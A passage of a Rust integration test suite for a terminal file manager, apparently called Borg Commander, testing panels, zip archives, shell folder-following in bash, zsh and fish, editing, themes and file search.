use std::{
    fs,
    io::Write,
    path::{Path, PathBuf},
};

use anyhow::{Context, Result, ensure};
use borg_testkit::{Fixture, Session, Shell, Snapshot, keys};
use crossterm::event::KeyCode;

const BORG: &str = env!("CARGO_BIN_EXE_borg");
const READY: &str = "4 items";
const PROMPT_FROM_BOTTOM: u16 = 3;
const MENU_TITLES: &str = "Left    File    Command    Remote    Options    Right";
const MENU_NAMES: [&str; 10] =
    ["Left", "File", "Command", "Remote", "Options", "Right", "Git", "Docker", "Search", "Encryption"];
const LEFT_MENU: usize = 0;
const FILE_MENU: usize = 1;
const OPTIONS_MENU: usize = 4;
const ENCRYPTION_MENU: usize = 9;
const FIRST_KEY: &str = "F1He";
const SPLASH_SUBTITLE: &str = "c o m m a n d e r";
const UNLOCK: &str = "borg";
const SEVEN: usize = 7;
/// How every dialog for an agent's request begins.
const AGENT_ASK: &str = "Remote wants to";
/// Longer than any request takes, so a lost answer fails the test rather than hanging it.
const MCP_ANSWER: std::time::Duration = std::time::Duration::from_secs(120);
const CREW: [&str; 9] =
    ["1.drone", "2.drone", "3.drone", "4.drone", "5.drone", "6.drone", "7.drone", "8.drone", "9.drone"];
const CRUMB_SEPARATOR: &str = " › ";
const TOP_LEFT_CORNERS: [char; 4] = ['┌', '╭', '┏', '╔'];
const TOP_RIGHT_CORNERS: [char; 4] = ['┐', '╮', '┓', '╗'];

fn fixture() -> Result<Fixture> {
    let fixture = Fixture::new()?;
    fixture.dir("alpha/inner")?;
    fixture.file("alpha/one.txt", "1\n")?;
    fixture.dir("beta")?;
    fixture.file("notes.txt", "hello\n")?;
    fixture.executable("run.sh", "#!/bin/sh\necho ran-script\n")?;
    fixture.file(".secret", "x\n")?;
    fixture.freeze()?;
    fixture.configure("return-to-panels = false\n")?;
    Ok(fixture)
}

fn start(fixture: &Fixture, label: &str) -> Result<Session> {
    start_with(fixture, label, Shell::Bash)
}

fn start_with(fixture: &Fixture, label: &str, shell: Shell) -> Result<Session> {
    let mut session = Session::builder(BORG, fixture).shell(shell).label(label).spawn()?;
    session.wait_text(READY)?;
    session.wait_until("shell prompt", |s| prompt(s).starts_with('$'))?;
    Ok(session)
}

fn holds(path: &Path, text: &str) -> bool {
    fs::read_to_string(path).is_ok_and(|found| found == text)
}

/// A command that runs until Ctrl-C ends it. It makes `marker` itself, once it holds the
/// terminal, so a Ctrl-C sent after `marker` appears reaches it. A marker made by a command
/// before it would let the Ctrl-C arrive while the shell still waits for that one, and a shell
/// whose child exits normally takes the Ctrl-C as handled and goes on.
fn interruptible(marker: &str) -> String {
    format!("tee {marker}")
}

/// Filters the activity monitor by `pid` and moves the cursor to the row whose PID column is
/// `pid`. Other PIDs can contain it, so the filter can list more rows than that one.
fn select_process(app: &mut Session, pid: u32) -> Result<Snapshot> {
    app.send("/")?.send(pid.to_string())?.send(keys::enter())?;
    let mut screen = app.wait_until("the process listed under the PID filter", |s| {
        let filtered = s
            .lines()
            .iter()
            .any(|line| line.contains("Filter") && line.contains(&format!(" {pid} ")) && line.contains(" of "));
        filtered && process_row(s, pid).is_some() && activity_cursor(s).is_some()
    })?;
    let selected = format!("· PID {pid} ·");
    for _ in activity_rows(&screen) {
        let (Some(cursor), Some(target)) = (activity_cursor(&screen), process_row(&screen, pid)) else { break };
        if cursor == target {
            return app.wait_until("the process selected", |s| s.contains(&selected));
        }
        app.send(if target < cursor { keys::up() } else { keys::down() })?;
        screen =
            app.wait_until("the cursor on another process", |s| activity_cursor(s).is_some_and(|y| y != cursor))?;
    }
    anyhow::bail!("could not select PID {pid}\n{}", screen.text())
}

fn process_row(s: &Snapshot, pid: u32) -> Option<u16> {
    let pid = pid.to_string();
    let panel = left_panel(s);
    let lines: Vec<&str> = panel.lines().collect();
    activity_rows(s).find(|&y| {
        let first_number = lines
            .get(usize::from(y))
            .and_then(|line| line.split(|c: char| !c.is_ascii_digit()).find(|n| !n.is_empty()));
        first_number == Some(pid.as_str())
    })
}

/// Approves an agent's ask once its dialog takes Yes: one that appears right after a key
/// ignores Yes for a moment.
/// Approves an agent's request once the dialog takes Y, which it ignores for a moment after
/// opening over typing. Waiting for the dialog to close keeps the next request's dialog from
/// being mistaken for this one.
fn approve(app: &mut Session) -> Result<()> {
    app.pump(std::time::Duration::from_millis(600))?;
    app.send("y")?;
    app.wait_gone(AGENT_ASK)?;
    Ok(())
}

fn decline(app: &mut Session) -> Result<()> {
    app.send("n")?;
    app.wait_gone(AGENT_ASK)?;
    Ok(())
}

fn prompt(snapshot: &Snapshot) -> String {
    snapshot.lines()[usize::from(snapshot.rows() - PROMPT_FROM_BOTTOM)].clone()
}

fn open_theme_picker(app: &mut Session) -> Result<()> {
    open_menu(app, OPTIONS_MENU, "Theme…")?;
    app.send(keys::enter())?;
    app.wait_text("Enter keep")?;
    Ok(())
}

fn open_menu_index(snapshot: &Snapshot) -> Option<usize> {
    let bar = snapshot.style_at(0, 0).bg;
    MENU_NAMES.iter().position(|name| snapshot.find(name).is_some_and(|(x, y)| snapshot.style_at(x, y).bg != bar))
}

fn open_menu(app: &mut Session, index: usize, item: &str) -> Result<()> {
    app.send(keys::f(9))?;
    app.wait_text(MENU_TITLES)?;
    let current = open_menu_index(&app.settle()?).ok_or_else(|| anyhow::anyhow!("no menu is open"))?;
    let steps = (index + MENU_NAMES.len() - current) % MENU_NAMES.len();
    (0..steps).try_for_each(|_| app.send(keys::right()).map(drop))?;
    app.wait_text(item)?;
    Ok(())
}

fn choose(app: &mut Session, index: usize, item: &str) -> Result<()> {
    const BORDER_OFFSET: u16 = 3;
    const MAX_ITEMS: usize = 20;
    open_menu(app, index, item)?;
    for _ in 0..MAX_ITEMS {
        let snapshot = app.settle()?;
        let chosen = snapshot.find(item).is_some_and(|(x, y)| {
            snapshot.style_at(x, y).bg != snapshot.style_at(x.saturating_sub(BORDER_OFFSET), y).bg
        });
        if chosen {
            app.send(keys::enter())?;
            return Ok(());
        }
        app.send(keys::down())?;
    }
    anyhow::bail!("could not select {item:?}")
}

fn toggle_setting(app: &mut Session, label: &str) -> Result<()> {
    choose(app, OPTIONS_MENU, "Settings…")?;
    let screen = app.wait_text("saved immediately")?;
    let (x, y) = screen.find(label).ok_or_else(|| anyhow::anyhow!("setting missing: {label}"))?;
    app.send(mouse(0, x, y))?;
    app.send(keys::esc())?;
    app.wait_gone("saved immediately")?;
    Ok(())
}

fn panels_ready(s: &Snapshot) -> bool {
    s.lines().first().is_some_and(|top| top.starts_with(TOP_LEFT_CORNERS)) && prompt(s).starts_with('$')
}

fn status(snapshot: &Snapshot) -> String {
    snapshot.lines()[usize::from(snapshot.rows() - PROMPT_FROM_BOTTOM - 1)].trim_end().to_owned()
}

fn left_panel(s: &Snapshot) -> String {
    let half = usize::from(s.cols() / 2);
    s.lines().iter().map(|line| line.chars().take(half).collect::<String>()).collect::<Vec<_>>().join("\n")
}

fn right_panel(s: &Snapshot) -> String {
    let half = usize::from(s.cols() / 2);
    s.lines().iter().map(|line| line.chars().skip(half).collect::<String>()).collect::<Vec<_>>().join("\n")
}

fn marked_footer(count: usize) -> String {
    format!("{count} marked")
}

fn highlighted(snapshot: &Snapshot, name: &str) -> bool {
    let Some((x, y)) = snapshot.find(name) else { return false };
    let row_bg = snapshot.style_at(x, y).bg;
    let panel_bg = snapshot.style_at(x, y + 1).bg;
    row_bg != panel_bg
}

#[test]
fn startup_lists_both_panels() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "startup")?;
    let screen = app.checkpoint("panels")?;

    for expected in ["/ alpha", "/ beta", " notes.txt", "* run.sh", "Mar  4  2021", "10Quit", "9Menu", "5Copy"] {
        ensure!(screen.contains(expected), "missing {expected:?}\n{}", screen.text());
    }
    ensure!(!screen.contains(".secret"), "hidden file shown");
    ensure!(highlighted(&screen, ".."), "cursor not on parent row");
    Ok(())
}

#[test]
fn navigation_enters_and_returns_to_folder() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "navigation")?;

    app.send(keys::down())?;
    app.wait_until("cursor on alpha", |s| highlighted(s, "/ alpha"))?;
    app.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.checkpoint("inside-alpha")?;

    app.send(keys::left())?;
    let screen =
        app.wait_until("back in parent with alpha focused", |s| s.contains("/ beta") && highlighted(s, "/ alpha"))?;
    ensure!(!highlighted(&screen, "/ beta"));
    Ok(())
}

/// A zip archive in the fixture's folder with a folder and a file.
fn site_zip(fixture: &Fixture) -> Result<()> {
    let mut zip = zip::ZipWriter::new(fs::File::create(fixture.work().join("site.zip"))?);
    let options = zip::write::SimpleFileOptions::default();
    zip.add_directory("docs/", options)?;
    zip.start_file("docs/guide.md", options)?;
    zip.write_all(b"archive guide\n")?;
    zip.start_file("readme.md", options)?;
    zip.write_all(b"read me from the zip\n")?;
    zip.finish()?;
    Ok(())
}

/// Learned speeds of a byte a second for the drives the fixture's files lie on, so any change
/// to an archive asks the Long job question first.
fn crawling_drives(fixture: &Fixture) -> Result<()> {
    const CRAWLING: u64 = 1;
    let probe = borg_drives::Drives::default();
    let mut drives = serde_json::Map::new();
    for place in [fixture.work(), fixture.runtime()] {
        fs::create_dir_all(&place)?;
        let drive = probe.drive(&place);
        let learned = serde_json::json!({ "kind": drive.kind, "read": CRAWLING, "write": CRAWLING });
        drives.insert(drive.id, learned);
    }
    fs::create_dir_all(fixture.state())?;
    let known = serde_json::json!({ "format": 1, "drives": drives });
    fs::write(fixture.state().join("drives.json"), serde_json::to_vec(&known)?)?;
    Ok(())
}

/// The folders Borg unpacked files into for the viewer that are still there.
fn unpacked_views(fixture: &Fixture) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let mut pending = vec![fixture.runtime()];
    while let Some(dir) = pending.pop() {
        for entry in fs::read_dir(&dir).into_iter().flatten().flatten() {
            let path = entry.path();
            if path.is_dir() {
                if path.parent().and_then(Path::file_name).is_some_and(|name| name == "archive-view") {
                    found.push(path.clone());
                }
                pending.push(path);
            }
        }
    }
    found
}

#[test]
fn an_archive_opens_as_a_folder_views_deletes_and_copies_files_out() -> Result<()> {
    let fixture = fixture()?;
    site_zip(&fixture)?;
    let mut app = Session::builder(BORG, &fixture).shell(Shell::Bash).label("archive").spawn()?;
    app.wait_text("5 items")?;
    app.wait_until("shell prompt", |s| prompt(s).starts_with('$'))?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on the archive", |s| highlighted(s, " site.zip"))?;
    app.send(keys::enter())?;
    app.wait_until("the archive's files", |s| s.contains("▤ zip") && s.contains("readme.md") && s.contains("/ docs"))?;
    app.checkpoint("inside-archive")?;

    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on readme", |s| highlighted(s, " readme.md"))?;
    app.send(keys::f(3))?;
    app.wait_text("read me from the zip")?;
    ensure!(unpacked_views(&fixture).is_empty(), "the viewer's copy stays behind: {:?}", unpacked_views(&fixture));
    app.send(keys::esc())?;
    app.wait_until("back in the archive", |s| s.contains("▤ zip"))?;

    app.send(keys::f(8))?;
    app.wait_text("permanently")?;
    app.send(keys::enter())?;
    app.wait_gone("permanently")?;
    ensure!(app.settle()?.contains("readme.md"), "No is selected first and keeps the file");
    app.send(keys::f(8))?;
    app.wait_text("permanently")?;
    app.send("y")?;
    app.wait_until("readme gone from the archive", |s| s.contains("▤ zip") && !s.contains("readme.md"))?;
    let left = zip::ZipArchive::new(fs::File::open(fixture.work().join("site.zip"))?)?;
    ensure!(left.index_for_name("readme.md").is_none(), "the archive still holds readme.md");
    ensure!(left.index_for_name("docs/guide.md").is_some(), "the archive lost docs/guide.md");
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on docs", |s| highlighted(s, "/ docs"))?;
    app.send(keys::f(5))?;
    app.wait_text("Copy")?;
    app.send(keys::enter())?;
    let copied = fixture.work().join("docs/guide.md");
    app.wait_until("docs copied out", |_| holds(&copied, "archive guide\n"))?;

    app.send(keys::left())?;
    app.wait_until("back beside the archive", |s| !s.contains("▤ zip") && highlighted(s, " site.zip"))?;
    Ok(())
}

#[test]
fn a_long_job_question_for_a_save_in_an_archive_shows_over_the_editor() -> Result<()> {
    let fixture = fixture()?;
    site_zip(&fixture)?;
    crawling_drives(&fixture)?;
    let mut app = Session::builder(BORG, &fixture).shell(Shell::Bash).label("archive-save-question").spawn()?;
    app.wait_text("5 items")?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on the archive", |s| highlighted(s, " site.zip"))?;
    app.send(keys::enter())?;
    app.wait_until("the archive's files", |s| s.contains("▤ zip") && s.contains("readme.md"))?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on readme", |s| highlighted(s, " readme.md"))?;
    app.send(keys::f(4))?;
    app.wait_text("Long job")?;
    app.send("s")?;
    app.wait_text("read me from the zip")?;
    app.send("edited ")?;
    app.send(keys::f(2))?;
    app.wait_until("the question over the editor", |s| s.contains("Long job") && s.contains("edited read me"))?;
    app.send("s")?;
    app.wait_gone("Long job")?;
    let saved = fixture.work().join("site.zip");
    app.wait_until("the edit in the archive", |_| {
        zip::ZipArchive::new(fs::File::open(&saved).expect("the archive"))
            .ok()
            .and_then(|mut zip| std::io::read_to_string(zip.by_name("readme.md").ok()?).ok())
            .is_some_and(|text| text == "edited read me from the zip\n")
    })?;
    Ok(())
}

#[test]
fn typed_command_runs_in_shell_and_ctrl_o_returns() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "command")?;

    app.send("echo borg-$((40+2))")?;
    app.wait_until("command in prompt row", |s| prompt(s) == "$ echo borg-$((40+2))")?;
    app.checkpoint("typing")?;

    app.send(keys::enter())?;
    app.wait_text("borg-42")?;
    app.wait_gone(READY)?;
    app.checkpoint("shell-view")?;

    app.send(keys::ctrl('o'))?;
    app.wait_text(READY)?;
    Ok(())
}

#[test]
fn command_output_with_tabs_renders_in_the_console() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "tab-output")?;
    app.send("printf 'tab\\tseparated\\n'")?.send(keys::enter())?;
    let screen = app.wait_text("separated")?;
    ensure!(screen.lines().iter().any(|line| line.contains("tab") && line.contains("separated")));
    app.send(keys::ctrl('o'))?;
    app.wait_text(READY)?;
    Ok(())
}

#[test]
fn shift_enter_edits_the_shell_buffer_in_place_in_each_shell() -> Result<()> {
    const FIRST: &str = "touch first-ran;";
    const SECOND: &str = "touch second-ran";
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fixture.configure("")?;
        let mut app = start_with(&fixture, &format!("inline-newline-{}", shell.program()), shell)?;
        let baseline = app.wait_text(READY)?.find(READY).unwrap().1;
        app.send(format!("{FIRST}{SECOND}"))?;
        app.wait_text(SECOND)?;
        app.send(keys::ctrl('a'))?.send(keys::right().repeat(FIRST.len()))?;
        app.send(keys::with(KeyCode::Enter, crossterm::event::KeyModifiers::SHIFT))?;
        let screen = app.wait_until("newline splits the command at its cursor", |s| {
            s.find(FIRST).zip(s.find(SECOND)).is_some_and(|((_, first), (_, second))| second > first)
        })?;
        ensure!(screen.find(READY).unwrap().1 < baseline, "panels should shrink above the command");
        ensure!(!screen.contains("Borg console"), "editing should keep the panels visible");
        ensure!(!screen.contains("Alt-Enter run"), "newlines should use the shell prompt");
        ensure!(!fixture.work().join("first-ran").exists(), "newline must not execute the first line");
        ensure!(!fixture.work().join("second-ran").exists());
        app.send(keys::key(KeyCode::Backspace))?;
        app.wait_until("backspace joins the lines", |s| {
            s.contains(&format!("{FIRST}{SECOND}")) && s.find(READY).is_some_and(|(_, y)| y == baseline)
        })?;
        app.send(keys::ctrl('j'))?;
        app.wait_until("Ctrl-J inserts the same newline", |s| {
            s.find(FIRST).zip(s.find(SECOND)).is_some_and(|((_, a), (_, b))| b > a)
        })?;
        app.send("printf 'INSERTED\\n'; ")?.send(keys::enter())?;
        app.wait_until("both lines executed and panels restored", |s| {
            panels_ready(s) && left_panel(s).contains("6 items")
        })?;
        ensure!(fixture.work().join("first-ran").exists());
        ensure!(fixture.work().join("second-ran").exists());
        let screen = app.snapshot();
        ensure!(screen.find("6 items").unwrap().1 == baseline, "prompt should collapse after execution");
    }
    Ok(())
}

#[test]
fn shell_cd_moves_active_panel() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "shell-cd")?;

    app.send("cd alpha")?;
    app.wait_until("typed", |s| prompt(s).contains("cd alpha"))?;
    app.send(keys::enter())?;
    app.wait_until("panel followed shell", |s| s.contains("one.txt") && s.contains("/ inner"))?;
    ensure!(!app.settle()?.contains("Borg console"), "a typed cd keeps the panels in view");
    Ok(())
}

#[test]
fn panel_navigation_moves_shell_before_next_command() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "panel-cd")?;

    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.send("pwd")?.send(keys::enter())?;
    let expected = fixture.work().join("alpha").display().to_string();
    app.wait_until("pwd output", |s| s.lines().iter().any(|line| line == &expected))?;
    Ok(())
}

#[test]
fn a_command_typed_while_the_shell_follows_the_panel_runs_in_the_shell() -> Result<()> {
    let fixture = fixture()?;
    // A slow cd keeps what the shell writes meanwhile out of sight, while the command is typed.
    fs::write(fixture.home().join(".bashrc"), "PS1='$ '\ncd() { sleep 1; builtin cd \"$@\"; }\n")?;
    let mut app = start(&fixture, "slow-cd")?;
    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.send("pwd")?;
    app.pump(std::time::Duration::from_millis(500))?;
    app.send(keys::enter())?;
    let expected = fixture.work().join("alpha").display().to_string();
    app.wait_until("pwd output", |s| s.lines().iter().any(|line| line == &expected))?;
    Ok(())
}

#[test]
fn zsh_follows_panel_folders_without_echoing_cd_commands() -> Result<()> {
    if Shell::Zsh.locate().is_none() {
        return Ok(());
    }
    let fixture = fixture()?;
    fs::write(fixture.home().join(".zshrc"), "PROMPT='$ %1~ '\nRPROMPT=''\nPROMPT_EOL_MARK=''\n")?;
    let mut app = start_with(&fixture, "zsh-silent-cd", Shell::Zsh)?;
    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.send(keys::ctrl('o'))?;
    let console = app.wait_until("prompt redrawn in the panel folder", |s| s.contains("$ alpha"))?;
    ensure!(!console.contains("cd '"), "the folder change was echoed:\n{}", console.text());
    app.send("pwd")?.send(keys::enter())?;
    let expected = fixture.work().join("alpha").display().to_string();
    let output = app.wait_until("pwd output", |s| s.lines().iter().any(|line| line == &expected))?;
    ensure!(!output.contains("cd '"), "the folder change was echoed:\n{}", output.text());
    app.send(keys::ctrl('o'))?;
    app.wait_text("one.txt")?;
    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text("0 items")?;
    app.send("pwd")?.send(keys::enter())?;
    let inner = fixture.work().join("alpha/inner").display().to_string();
    let typed = app.wait_until("pwd typed from the panels", |s| s.lines().iter().any(|line| line == &inner))?;
    ensure!(!typed.contains("cd '"), "the folder change was echoed:\n{}", typed.text());
    Ok(())
}

#[test]
fn the_folder_picker_shows_after_zsh_follows_the_panel_and_its_prompt_grows() -> Result<()> {
    const PICKER: &str = "Esc Hide";
    if Shell::Zsh.locate().is_none() {
        return Ok(());
    }
    let fixture = fixture()?;
    fs::write(fixture.home().join(".zshrc"), "PROMPT='$ %1~ '\nRPROMPT=''\nPROMPT_EOL_MARK=''\n")?;
    let mut app = start_with(&fixture, "zsh-silent-cd-picker", Shell::Zsh)?;
    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.send("cd in")?;
    app.wait_until("the shell in alpha and the picker offering inner", |s| {
        prompt(s).starts_with("$ alpha cd in") && s.contains(PICKER) && s.contains("alpha/inner")
    })?;
    app.send(keys::up())?.send(keys::enter())?;
    app.wait_until("the panel in inner and the line cleared", |s| {
        s.contains("0 items") && prompt(s).trim() == "$ alpha"
    })?;
    app.send(keys::enter())?;
    app.wait_text("one.txt")?;
    app.send(keys::key(KeyCode::Home))?.send(keys::enter())?;
    app.wait_until("the left panel back in work", |s| left_panel(s).contains(READY))?;
    app.send("cd ")?;
    app.wait_until("the shell back in work, its prompt shorter, and the picker", |s| {
        prompt(s).starts_with("$ work cd") && s.contains(PICKER)
    })?;
    Ok(())
}

#[test]
fn the_folder_picker_shows_in_zsh_started_without_the_system_zshrc() -> Result<()> {
    if Shell::Zsh.locate().is_none() {
        return Ok(());
    }
    let fixture = fixture()?;
    fs::write(fixture.home().join(".zshenv"), "unsetopt GLOBAL_RCS\n")?;
    let mut app = start_with(&fixture, "zsh-no-system-zshrc", Shell::Zsh)?;
    app.send("cd al")?;
    app.wait_until("the picker offering alpha", |s| s.contains("Esc Hide") && s.contains("work/alpha"))?;
    Ok(())
}

#[test]
fn tab_switches_panels_after_zsh_reports_a_finished_job_above_its_prompt() -> Result<()> {
    if Shell::Zsh.locate().is_none() {
        return Ok(());
    }
    let fixture = fixture()?;
    fs::write(fixture.home().join(".zshrc"), "PROMPT='$ %1~ '\nRPROMPT=''\nPROMPT_EOL_MARK=''\nsetopt NOTIFY\n")?;
    let mut app = start_with(&fixture, "zsh-job-notice", Shell::Zsh)?;
    let borders = |s: &Snapshot| (s.style_at(0, 0).fg, s.style_at(s.cols() / 2, 0).fg);
    let (active, inactive) = borders(&app.settle()?);
    app.send(keys::ctrl('o'))?;
    app.wait_until("the shell view", |s| !panels_ready(s))?;
    app.send("sleep 1 &")?.send(keys::enter())?;
    app.wait_text("+ done")?;
    app.send(keys::ctrl('o'))?;
    app.wait_until("the panels with an empty command line", |s| panels_ready(s) && prompt(s).trim() == "$ work")?;
    app.send(keys::tab())?;
    app.wait_until("right panel active", |s| borders(s) == (inactive, active))?;
    Ok(())
}

#[test]
fn bash_and_fish_follow_panel_folders_without_leaving_cd_commands_on_screen() -> Result<()> {
    for (shell, _) in Shell::available().into_iter().filter(|(shell, _)| *shell != Shell::Zsh) {
        let fixture = fixture()?;
        fs::write(fixture.home().join(".bashrc"), "PS1='$ \\W '\n")?;
        fs::create_dir_all(fixture.home().join(".config/fish"))?;
        let prompt = "function fish_prompt; printf '$ %s ' (basename $PWD); end\n";
        fs::write(fixture.home().join(".config/fish/config.fish"), prompt)?;
        let mut app = start_with(&fixture, &format!("concealed-cd-{}", shell.program()), shell)?;
        app.send(keys::down())?.send(keys::enter())?;
        app.wait_text("one.txt")?;
        app.send(keys::ctrl('o'))?;
        let console = app.wait_until("prompt redrawn in the panel folder", |s| s.contains("$ alpha"))?;
        ensure!(!console.contains("cd '"), "the folder change was shown:\n{}", console.text());
        app.send("pwd")?.send(keys::enter())?;
        let expected = fixture.work().join("alpha").display().to_string();
        let output = app.wait_until("pwd output", |s| s.lines().iter().any(|line| line == &expected))?;
        ensure!(!output.contains("cd '"), "the folder change stayed in the console:\n{}", output.text());
    }
    Ok(())
}

#[test]
fn f4_edits_a_file_in_borg_and_saves_it_in_place() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "editor")?;
    app.send(keys::ctrl('s'))?.send("notes")?;
    app.wait_until("cursor on notes", |s| highlighted(s, "notes.txt"))?;
    app.send(keys::enter())?.send(keys::f(4))?;
    app.wait_text("Ln 1, Col 1")?;
    app.send("hi ")?;
    app.wait_text("modified")?;
    app.send(keys::ctrl('s'))?;
    app.wait_text("Saved")?;
    ensure!(fs::read_to_string(fixture.work().join("notes.txt"))? == "hi hello\n");
    app.send(keys::esc())?;
    app.wait_until("back in the panels", |s| highlighted(s, "notes.txt"))?;
    Ok(())
}

#[test]
fn tab_switches_panels_on_empty_line_and_completes_otherwise() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "tab")?;

    let borders = |s: &Snapshot| (s.style_at(0, 0).fg, s.style_at(s.cols() / 2, 0).fg);
    let (active, inactive) = borders(&app.settle()?);
    ensure!(active != inactive, "panels must differ when one is active");

    app.send(keys::tab())?;
    app.wait_until("right panel active", |s| borders(s) == (inactive, active))?;

    app.send("cat not")?.send(keys::tab())?;
    app.wait_until("completion in prompt", |s| prompt(s) == "$ cat notes.txt")?;
    Ok(())
}

#[test]
fn enter_runs_executables() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "executable")?;

    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on run.sh", |s| highlighted(s, "* run.sh"))?;
    app.send(keys::enter())?;
    app.wait_text("ran-script")?;
    Ok(())
}

#[test]
fn full_screen_programs_capture_every_key() -> Result<()> {
    const KEY_GRABBER: &str = "keygrab.sh";
    const SCRIPT: &str = r#"stty raw -echo
printf '\033[?1049h\033[Hwaiting-for-key'
key=$(dd bs=1 count=1 2>/dev/null)
stty sane
printf '\033[?1049l'
echo "got=$(printf '%s' "$key" | od -An -tu1 | tr -d ' ')"
"#;
    const CTRL_O_CODE: &str = "got=15";

    let fixture = fixture()?;
    let script = fixture.home().join(KEY_GRABBER);
    fs::write(&script, SCRIPT)?;
    let mut app = start(&fixture, "fullscreen")?;

    app.send(format!("sh '{}'", script.display()))?.send(keys::enter())?;
    app.wait_until("full-screen program running", |s| s.contains("waiting-for-key") && !s.contains(READY))?;
    app.send(keys::ctrl('o'))?;
    app.wait_until("panels back once the program exits", |s| s.contains(READY) && !s.contains("waiting-for-key"))?;

    app.send(keys::ctrl('o'))?;
    app.wait_until("ctrl-o was delivered to the program", |s| s.contains(CTRL_O_CODE) && !s.contains(READY))?;
    Ok(())
}

#[test]
fn ctrl_o_stays_with_borg_while_a_program_leaves_echo_on() -> Result<()> {
    const STARTUP: &str = "startup.sh";
    const SCRIPT: &str = r#"stty -icanon
echo still-starting
while key=$(dd bs=1 count=1 2>/dev/null); [ "$key" != q ]; do
  echo "got=$(printf '%s' "$key" | od -An -tu1 | tr -d ' ')"
done
stty sane
echo started
"#;
    const CTRL_O_CODE: &str = "got=15";

    let fixture = fixture()?;
    let script = fixture.home().join(STARTUP);
    fs::write(&script, SCRIPT)?;
    let mut app = start(&fixture, "echoing-program")?;

    app.send(format!("sh '{}'", script.display()))?.send(keys::enter())?;
    app.wait_until("program running", |s| s.contains("still-starting") && !s.contains(READY))?;
    app.send(keys::ctrl('o'))?;
    app.wait_until("panels back while the program runs", |s| s.contains(READY))?;
    app.send(keys::ctrl('o'))?;
    let console = app.wait_until("console again", |s| s.contains("still-starting") && !s.contains(READY))?;
    ensure!(!console.contains(CTRL_O_CODE), "the program got Ctrl-O\n{}", console.text());
    app.send("q")?;
    app.wait_text("started")?;
    Ok(())
}

#[test]
fn hidden_files_toggle() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "hidden")?;

    app.send(keys::alt(KeyCode::Char('.')))?;
    app.wait_text(".secret")?;
    app.send(keys::alt(KeyCode::Char('.')))?;
    app.wait_gone(".secret")?;
    Ok(())
}

#[test]
fn alt_r_reloads_a_folder_changed_behind_borgs_back() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "reload")?;
    fixture.file("arrived.txt", "new\n")?;
    app.pump(std::time::Duration::from_millis(300))?;
    ensure!(!app.snapshot().contains("arrived.txt"), "the panel showed the new file before Alt-R");
    app.send(keys::alt(KeyCode::Char('r')))?;
    app.wait_text("arrived.txt")?;
    Ok(())
}

#[test]
fn theme_picker_previews_saves_and_restores_on_restart() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "theme-picker")?;
    let before = app.settle()?.style_of("notes.txt").map(|s| s.bg);

    open_theme_picker(&mut app)?;
    app.send(keys::down())?;
    app.wait_until("aurora preview", |s| s.style_of("notes.txt").map(|c| c.bg) != before)?;
    app.checkpoint("picker")?;

    app.send(keys::enter())?;
    app.wait_gone("Enter keep")?;
    let chosen_bg = app.settle()?.style_of("notes.txt").map(|s| s.bg);
    let saved = fs::read_to_string(fixture.config_file())?;
    ensure!(saved.contains("theme = \"aurora\""), "config was {saved:?}");

    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    app.wait_exit()?;
    drop(app);

    let mut again = start(&fixture, "theme-restored")?;
    let restored = again.settle()?;
    ensure!(restored.style_of("notes.txt").map(|s| s.bg) == chosen_bg, "theme not restored\n{}", restored.text());
    Ok(())
}

#[test]
fn searches_match_any_case_and_composition_and_are_listed_again_after_a_restart() -> Result<()> {
    let fixture = fixture()?;
    // Spelled with a combining breve, as macOS often keeps such names.
    fixture.file("alpha/inner/Регламент передачи ключеи\u{306}.pdf", "%PDF\n")?;
    let mut app = start(&fixture, "search-history")?;
    app.send(keys::ctrl('f'))?;
    app.wait_text("Name or glob")?;
    app.send(keys::ctrl('u'))?;
    app.send("*регламент*")?;
    app.send(keys::enter())?;
    app.wait_until("the decomposed name found by a lower-case glob", |s| {
        s.contains("1/1 items") && s.contains("finished") && s.contains("Регламент")
    })?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    app.wait_exit()?;
    drop(app);

    let mut again = start(&fixture, "search-history-restored")?;
    again.send(keys::ctrl('f'))?;
    again.wait_text("Recent searches")?;
    again.send(keys::ctrl('u'))?;
    let form = again.wait_until("the search listed once", |s| s.text().matches("*регламент*").count() == 1)?;
    let (x, y) = form.find("*регламент*").unwrap();
    again.send(mouse(0, x, y))?;
    again.wait_until("the listed search taken", |s| s.text().matches("*регламент*").count() == 2)?;
    Ok(())
}

#[test]
fn a_contents_search_lists_the_files_with_the_text_and_f3_opens_the_viewer_on_the_match() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("alpha/inner/plan.md", "# Plan\n\nShip the release.\nThen send the Release notes.\n")?;
    fixture.file("beta/blob.bin", "release\0\0")?;
    let mut app = start(&fixture, "contents-search")?;
    app.send(keys::ctrl('f'))?;
    app.wait_text("Containing")?;
    app.send(keys::tab())?;
    app.send("release")?;
